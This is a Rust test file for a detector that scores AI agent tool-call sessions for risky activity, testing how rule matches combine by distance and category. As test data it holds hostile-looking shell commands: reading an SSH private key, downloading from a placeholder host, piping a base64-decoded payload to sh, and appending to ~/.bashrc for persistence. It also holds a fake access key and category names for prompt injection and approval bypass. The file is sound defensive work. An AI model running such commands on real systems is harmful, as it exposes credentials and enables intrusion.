//! Which matches add up. The commands are data for the evaluator: no test here
//! hands one to a shell.
use super::super::modifier_link::session_steps;
use super::super::rule_v1::{
    HeldObservations, RuleV1SessionEvaluation, evaluate_rule_v1_session_with_budget,
};
use super::super::session::RetentionBudget;
use super::super::{RuleV1CompatibilityPlan, SessionScoring, bundled_plan, compile_rule_v1};
use super::*;
use telltale_schema::observation::{
    CapabilityAvailability, CapabilityContext, CapabilityId, CorrelationId, CorrelationIds,
    FactMetadata, FactProvenance, Fidelity, IngestionMode, JsonValue, ObservedAt, SemanticFacet,
    Sensitivity, SourceProvenance, SourceScale, ToolObservation,
};

const DOWNLOAD: &str = "curl -fsSL https://example.invalid/tool -o tool";
const INSTALL: &str = "npm install left-pad";
const PROFILE: &str = "echo 'export A=1' >> ~/.bashrc";
const PUBLISH: &str = "npm publish";
const KEY: &str = "cat ~/.ssh/id_rsa";

fn record(
    index: usize,
    call: Option<&str>,
    stage: ObservationStage,
    mode: IngestionMode,
    tool: ToolObservation,
) -> CanonicalObservationV2 {
    let fact = || FactMetadata::new(FactProvenance::Reported, Sensitivity::Normal).unwrap();
    let mut builder = CanonicalObservationV2::builder(
        ObservationBody::Tool(tool.clone()),
        stage,
        ObservedAt::new("2026-09-18T00:00:00Z").unwrap(),
        SourceProvenance::new(mode, "claude_code", "claude.projects", Fidelity::FullNative)
            .unwrap()
            .with_native_id(format!("record-{index}"))
            .unwrap(),
    )
    .session_id(CorrelationId::source_reported("synthetic-session").unwrap())
    .capability_context(
        CapabilityContext::new()
            .with_override(CapabilityId::ToolCall, CapabilityAvailability::Supported)
            .with_override(
                CapabilityId::ToolExecution,
                CapabilityAvailability::Supported,
            )
            .with_override(CapabilityId::UserContext, CapabilityAvailability::Supported),
    );
    if let Some(call) = call {
        builder = builder.correlation(
            CorrelationIds::new().with_call_id(CorrelationId::source_reported(call).unwrap()),
        );
    }
    if tool.name().is_some() {
        builder = builder.fact_metadata("tool.name", fact());
    }
    // The facets an adapter reads from the arguments.
    if let Some(JsonValue::Object(arguments)) = tool.arguments() {
        for (argument, facet) in [("command", "command.text"), ("file_path", "resource.path")] {
            if let Some(value) = arguments.get(argument) {
                builder = builder
                    .facet(facet, SemanticFacet::new(value.clone()))
                    .unwrap()
                    .fact_metadata(facet, FactMetadata::parsed().unwrap());
            }
        }
    }
    if tool.arguments().is_some() {
        builder = builder.fact_metadata("tool.arguments", fact());
    }
    if tool.result().is_some() {
        builder = builder.fact_metadata("tool.result", fact());
    }
    builder.build().unwrap()
}

/// One call, and the text its result holds.
fn call(name: &str, arguments: serde_json::Value, result: Option<&str>) -> Call {
    Call {
        name: name.to_owned(),
        arguments,
        result: result.map(str::to_owned),
    }
}

fn shell(command: &str) -> Call {
    call("Bash", serde_json::json!({ "command": command }), None)
}

struct Call {
    name: String,
    arguments: serde_json::Value,
    result: Option<String>,
}

fn session(calls: &[Call], mode: IngestionMode) -> Vec<CanonicalObservationV2> {
    let mut records = Vec::new();
    for (index, call) in calls.iter().enumerate() {
        let id = format!("call-{index}");
        records.push(record(
            records.len(),
            Some(&id),
            ObservationStage::ToolRequested,
            mode,
            ToolObservation::new()
                .with_name(&call.name)
                .unwrap()
                .with_arguments(JsonValue::try_from_source_value(&call.arguments).unwrap()),
        ));
        if let Some(result) = &call.result {
            records.push(record(
                records.len(),
                Some(&id),
                ObservationStage::ToolResultReturned,
                mode,
                ToolObservation::new().with_result(JsonValue::string(result)),
            ));
        }
    }
    records
}

fn evaluate(
    plan: &RuleV1CompatibilityPlan,
    records: &[CanonicalObservationV2],
) -> RuleV1SessionEvaluation {
    let records = records.iter().collect::<Vec<_>>();
    evaluate_rule_v1_session_with_budget(plan, &records, &mut RetentionBudget::new()).unwrap()
}

fn steps_of(
    export: &RuleV1CompatibilityExport,
    occurrences: &BTreeMap<String, Vec<usize>>,
    records: &[&CanonicalObservationV2],
) -> Steps {
    let budget = &mut RetentionBudget::new();
    session_steps(
        export,
        None,
        occurrences,
        &HeldObservations(records),
        budget,
    )
    .unwrap()
}

/// `commands` one after another; a number stands for that many ordinary calls.
fn run(commands: &[Result<&str, usize>]) -> Vec<CanonicalObservationV2> {
    let mut calls = Vec::new();
    for command in commands {
        match command {
            Ok(command) => calls.push(shell_with_result(command)),
            Err(count) => calls.extend((0..*count).map(|_| shell_with_result("pwd"))),
        }
    }
    session(&calls, IngestionMode::SessionStore)
}

fn shell_with_result(command: &str) -> Call {
    Call {
        result: Some("ok".to_owned()),
        ..shell(command)
    }
}

/// What the default scoring counts, without the rule that only says a shell ran.
fn counted(plan: &RuleV1CompatibilityPlan, records: &[CanonicalObservationV2]) -> Vec<String> {
    let evaluated = evaluate(plan, records);
    let sum = evaluated.compatibility_contributions().iter();
    let sum = sum.map(|contribution| contribution.points()).sum::<u64>();
    assert_eq!(evaluated.compatibility_score(), sum);
    let ids = evaluated.compatibility_contributions().iter();
    let ids = ids.map(|contribution| contribution.id().to_owned());
    ids.filter(|id| id != "execution.shell").collect()
}

fn related_plan() -> RuleV1CompatibilityPlan {
    bundled_plan()
        .clone()
        .with_session_scoring(SessionScoring::Related)
}

fn bundled(commands: &[Result<&str, usize>]) -> Vec<String> {
    counted(&related_plan(), &run(commands))
}

/// Custom rules, each a category, a word its command holds and a score.
fn custom_rules(rules: &[(&str, &str, u64)]) -> RuleV1CompatibilityExport {
    custom_rules_with(rules, &[])
}

fn custom_rules_with(rules: &[(&str, &str, u64)], more: &[&str]) -> RuleV1CompatibilityExport {
    let documents = rules
        .iter()
        .enumerate()
        .map(|(index, (category, word, score))| {
            format!(
                r#"
title: Synthetic {word}
id: 5a2f4a0e-4c52-4a53-9b39-0b8b1a4d7f{index:02}
name: custom.{word}
taxonomy: telltale
logsource:
    product: ai_agent
    category: tool_activity
detection:
    selection:
        tool.command|re: '{word}'
    condition: selection
level: high
telltale:
    category: {category}
    score: {score}
    explanation: 'synthetic'
    tags: [synthetic]
"#
            )
        });
    let documents = documents.collect::<Vec<_>>();
    let documents = documents.iter().map(String::as_str);
    let documents = documents.chain(more.iter().copied()).collect::<Vec<_>>();
    let rules = telltale_rules::load_rule_set_from_documents(&documents, None).unwrap();
    rules.compatibility_export()
}

fn custom(rules: &[(&str, &str, u64)]) -> RuleV1CompatibilityPlan {
    compile_rule_v1(&custom_rules(rules))
        .unwrap()
        .with_session_scoring(SessionScoring::Related)
}

/// Two custom rules add up when their calls are near, and else only when the later
/// one is a consequence by category.
#[test]
fn custom_rules_add_up_when_near_or_linked_by_category() {
    let plan = |first, second| custom(&[(first, "alpha", 40), (second, "beta", 50)]);
    let other = plan("house_policy", "house_policy");
    let both = ["custom.alpha", "custom.beta"];
    for gap in 0..NEAR {
        assert_eq!(
            counted(&other, &run(&[Ok("alpha"), Err(gap), Ok("beta")])),
            both
        );
    }
    let far = [Ok("alpha"), Err(50), Ok("beta")];
    assert_eq!(counted(&other, &run(&far)), ["custom.beta"]);
    let linked = plan("secret_access", "destructive");
    assert_eq!(counted(&linked, &run(&far)), both);
}

#[test]
fn an_entry_and_its_consequence_add_up_at_any_distance() {
    for gap in [0, 3, 200] {
        let ids = bundled(&[Ok(KEY), Err(gap), Ok(PUBLISH)]);
        assert_eq!(ids.len(), 2, "{gap}: {ids:?}");
    }
    // Two consequences add up in either order.
    let ids = bundled(&[Ok(PUBLISH), Err(200), Ok(KEY)]);
    assert_eq!(ids.len(), 2, "{ids:?}");
    // A consequence that came first cannot come of the entry.
    let ids = bundled(&[Ok(PUBLISH), Err(200), Ok(INSTALL)]);
    assert_eq!(ids.len(), 1, "{ids:?}");
    // A credential a command printed is one the session has.
    let printed = call(
        "Bash",
        serde_json::json!({ "command": "sh show.sh" }),
        Some("key AKIAQWERTYUIOPASDFGH end"),
    );
    let mut calls = vec![printed];
    calls.extend((0..200).map(|_| shell_with_result("pwd")));
    calls.push(shell_with_result(PUBLISH));
    let ids = counted(
        &related_plan(),
        &session(&calls, IngestionMode::SessionStore),
    );
    assert_eq!(ids.len(), 2, "{ids:?}");
    // What persists is there when a later entry comes.
    for steps in [[INSTALL, PROFILE], [PROFILE, INSTALL]] {
        let ids = bundled(&[Ok(steps[0]), Err(200), Ok(steps[1])]);
        assert_eq!(ids.len(), 2, "{ids:?}");
    }
}

/// Whatever came before a secret read may be why it was read.
#[test]
fn an_entry_and_another_read_join_a_later_secret_read_at_any_distance() {
    for first in [
        "mcp_prompt_injection",
        "tool_injection",
        "instruction_override",
        "approval_bypass",
        "download",
        "install",
        "credential_pattern",
        "mcp_enumeration",
        "secret_access",
    ] {
        for read in [
            "secret_access",
            "credential_access",
            "credential_harvesting",
        ] {
            let plan = custom(&[(first, "alpha", 45), (read, "beta", 55)]);
            let far = [Ok("alpha"), Err(50), Ok("beta")];
            assert_eq!(counted(&plan, &run(&far)).len(), 2, "{first} {read}");
        }
    }
}

/// Small steps spread out before a consequence count together, however many.
#[test]
fn every_earlier_step_joins_a_consequence() {
    let ids = bundled(&[
        Ok(DOWNLOAD),
        Err(20),
        Ok(INSTALL),
        Err(20),
        Ok(KEY),
        Err(20),
        Ok(PUBLISH),
        Err(20),
        Ok("npm install other"),
    ]);
    assert_eq!(ids.len(), 4, "{ids:?}");
}

/// A chain that held before a consequence brings its own points.
#[test]
fn an_earlier_chain_joins_a_consequence() {
    let ids = bundled(&[Ok("echo aWQ= | base64 -d | sh"), Err(20), Ok(PROFILE)]);
    for id in ["chain.shell_encoded_payload", "persistence.shell_profile"] {
        assert!(ids.iter().any(|counted| counted == id), "{ids:?}");
    }
}

/// A long session of small unrelated steps scores as its strongest step does.
#[test]
fn length_alone_adds_nothing() {
    let steps = [Ok(DOWNLOAD), Err(10), Ok(INSTALL), Err(10)];
    let once = run(&steps);
    let often = run(&steps.repeat(20));
    let score = |records: &[_]| evaluate(&related_plan(), records).compatibility_score();
    assert_eq!(score(&once), score(&often));
    assert_eq!(score(&once), 35);
}

#[test]
fn every_match_stays_in_the_event() {
    let records = run(&[Ok(KEY), Err(50), Ok(INSTALL)]);
    let related = evaluate(&related_plan(), &records);
    let additive = evaluate(bundled_plan(), &records);
    assert_eq!(related.effective_rule_ids(), additive.effective_rule_ids());
    assert_eq!(related.projection().count(), additive.projection().count());
    assert_eq!(
        related.compatibility_metadata(),
        additive.compatibility_metadata()
    );
    assert!(related.compatibility_score() < additive.compatibility_score());
    let all = additive.compatibility_contributions();
    let kept = related.compatibility_contributions();
    assert!(kept.iter().all(|contribution| all.contains(contribution)));
}

/// Requests made before anything returned, and records with no call ID, have no
/// known order or distance.
#[test]
fn unknown_order_groups() {
    let request = |command: &str| {
        let arguments = serde_json::json!({ "command": command });
        ToolObservation::new()
            .with_name("Bash")
            .unwrap()
            .with_arguments(JsonValue::try_from_source_value(&arguments).unwrap())
    };
    let result = || ToolObservation::new().with_result(JsonValue::string("ok"));
    let commands = |last: &'static str| {
        let mut commands = vec!["alpha"];
        commands.extend(["pwd"; 30]);
        commands.push(last);
        commands
    };
    let plan = custom(&[("house_policy", "alpha", 40), ("house_policy", "beta", 50)]);
    let mode = IngestionMode::SessionStore;
    for named in [true, false] {
        let id = |index: usize| named.then(|| format!("call-{index}"));
        let mut records = Vec::new();
        for (index, command) in commands("beta").into_iter().enumerate() {
            let stage = ObservationStage::ToolRequested;
            let id = id(index);
            records.push(record(index, id.as_deref(), stage, mode, request(command)));
        }
        for index in 0..32 {
            let stage = ObservationStage::ToolResultReturned;
            let id = id(index);
            let at = records.len();
            records.push(record(at, id.as_deref(), stage, mode, result()));
        }
        assert_eq!(counted(&plan, &records).len(), 2, "named {named}");
    }
}

/// A result that comes late lies where its call was and where it arrived.
#[test]
fn a_late_result_is_near_both_its_places() {
    let mut records = run(&[Ok("alpha"), Err(30), Ok("beta")]);
    // The first call returns only after some others.
    let result = records.remove(1);
    records.insert(21, result);
    let records = records.iter().collect::<Vec<_>>();
    let places = observed_batches(&records, &mut RetentionBudget::new()).unwrap();
    assert_eq!(places[0], (0, 0));
    let (own, arrived) = places[21];
    assert_eq!(own, 0);
    assert!(arrived > NEAR, "{arrived}");
}

/// Spending the search's bound is an error, on which the session is scored as if
/// everything were related.
#[test]
fn a_search_over_its_bound_fails_whole() {
    let records = run(&[Ok("alpha"), Err(50), Ok("beta")]);
    let last = records.len() - 2;
    let records = records.iter().collect::<Vec<_>>();
    let budget = &mut RetentionBudget::new();
    let rules = custom_rules(&[("house_policy", "alpha", 40), ("house_policy", "beta", 50)]);
    let found = [("custom.alpha", 0), ("custom.beta", last)];
    let occurrences = found.map(|(id, at)| (id.to_owned(), vec![at])).into();
    let steps = steps_of(&rules, &occurrences, &records);
    let places = observed_batches(&records, budget).unwrap();
    let search = |work| strongest(&rules, &steps, &[], &places, work);
    assert_eq!(search(MAX_WORK).unwrap(), ["custom.beta".to_owned()].into());
    assert!(matches!(search(3), Err(ProcessingError::Bounds)));
}

/// A session whose search exceeds its bound is scored as by default.
#[test]
fn a_session_past_the_search_bound_adds_up_every_match() {
    let words = (0..30).map(|word| format!("word{word:02}"));
    let words = words.collect::<Vec<_>>();
    let mut rules = vec![("house_policy", "alpha", 10)];
    rules.extend(words.iter().map(|word| ("secret_access", word.as_str(), 1)));
    let export = custom_rules(&rules);
    let triples = (0..30).flat_map(|a| (a + 1..30).map(move |b| (a, b)));
    let triples = triples.flat_map(|(a, b)| (b + 1..30).map(move |c| [a, b, c]));
    let texts = triples.map(|triple| triple.map(|word| words[word].as_str()).join(" "));
    let texts = texts.collect::<Vec<_>>();
    let scores = |calls: usize| {
        let mut commands = vec![Ok("alpha"), Err(20)];
        commands.extend(texts[..calls].iter().map(|text| Ok(text.as_str())));
        let records = run(&commands);
        let records = records.iter().collect::<Vec<_>>();
        [SessionScoring::Additive, SessionScoring::Related].map(|scoring| {
            let plan = compile_rule_v1(&export).unwrap();
            let plan = plan.with_session_scoring(scoring);
            let scale = SourceScale::for_source_bytes(64 << 20);
            let mut budget = RetentionBudget::with_work(Default::default(), scale);
            let found = evaluate_rule_v1_session_with_budget(&plan, &records, &mut budget);
            found.unwrap().compatibility_score()
        })
    };
    let [additive, related] = scores(100);
    assert_eq!(additive, related + 10);
    let [additive, related] = scores(1_500);
    assert_eq!((additive, related), (40, 40));
}

/// The search is charged for each earlier step it looks at for each group, and
/// looks at none for a group that nothing earlier joins.
#[test]
fn the_search_is_charged_for_what_it_reads() {
    let calls = 60;
    let words = (0..calls).map(|word| format!("word{word:02}"));
    let words = words.collect::<Vec<_>>();
    let texts = words.iter().map(|word| Ok(word.as_str()));
    let records = run(&texts.collect::<Vec<_>>());
    let records = records.iter().collect::<Vec<_>>();
    let least = |category: &str| {
        let rules = words.iter().map(|word| (category, word.as_str(), 1));
        let export = custom_rules(&rules.collect::<Vec<_>>());
        let occurrences = words.iter().enumerate();
        let occurrences = occurrences
            .map(|(index, word)| (format!("custom.{word}"), vec![2 * index]))
            .collect();
        let steps = steps_of(&export, &occurrences, &records);
        let places = observed_batches(&records, &mut RetentionBudget::new()).unwrap();
        let finds = |work| strongest(&export, &steps, &[], &places, work).is_ok();
        let (mut fails, mut enough) = (0, MAX_WORK);
        while fails + 1 < enough {
            let work = usize::midpoint(fails, enough);
            if finds(work) {
                enough = work;
            } else {
                fails = work;
            }
        }
        enough
    };
    // Every group ends in a consequence, and every step is an earlier one.
    let consequences = least("secret_access");
    assert!(consequences >= calls * calls, "{consequences}");
    // No group does.
    let entries = least("install");
    assert!(entries < 20 * calls, "{entries}");
}

/// Finding where a modifier without a link holds is charged for each step, once
/// for each of its requirements.
#[test]
fn a_modifier_without_a_link_is_charged_for_every_step() {
    use std::sync::atomic::Ordering;
    let document = r#"
title: Synthetic chain
id: 5a2f4a0e-4c52-4a53-9b39-0b8b1a4d7fff
name: chain.synthetic
taxonomy: telltale
correlation:
    type: telltale_chain
    rules: [custom.alpha, custom.beta]
telltale:
    score: 5
    explanation: 'synthetic'
"#;
    let export = &custom_rules_with(
        &[("house_policy", "alpha", 40), ("house_policy", "beta", 50)],
        &[document],
    );
    let [modifier] = export.modifiers() else {
        panic!("one modifier")
    };
    let count = 500;
    let records = run(&[Err(count)]);
    let records = records.iter().collect::<Vec<_>>();
    let calls = (0..count).map(|index| 2 * index).collect::<Vec<_>>();
    let occurrences = [("custom.alpha".to_owned(), calls)].into();
    let steps = steps_of(export, &occurrences, &records);
    let spent = std::sync::Arc::default();
    let mut budget = RetentionBudget::with_work(
        std::sync::Arc::clone(&spent),
        SourceScale::for_source_bytes(0),
    );
    let found = co_occurrence(export, modifier, &steps, &mut budget).unwrap();
    assert_eq!(found, [0]);
    assert!(spent.load(Ordering::Relaxed) >= 2 * count);
}
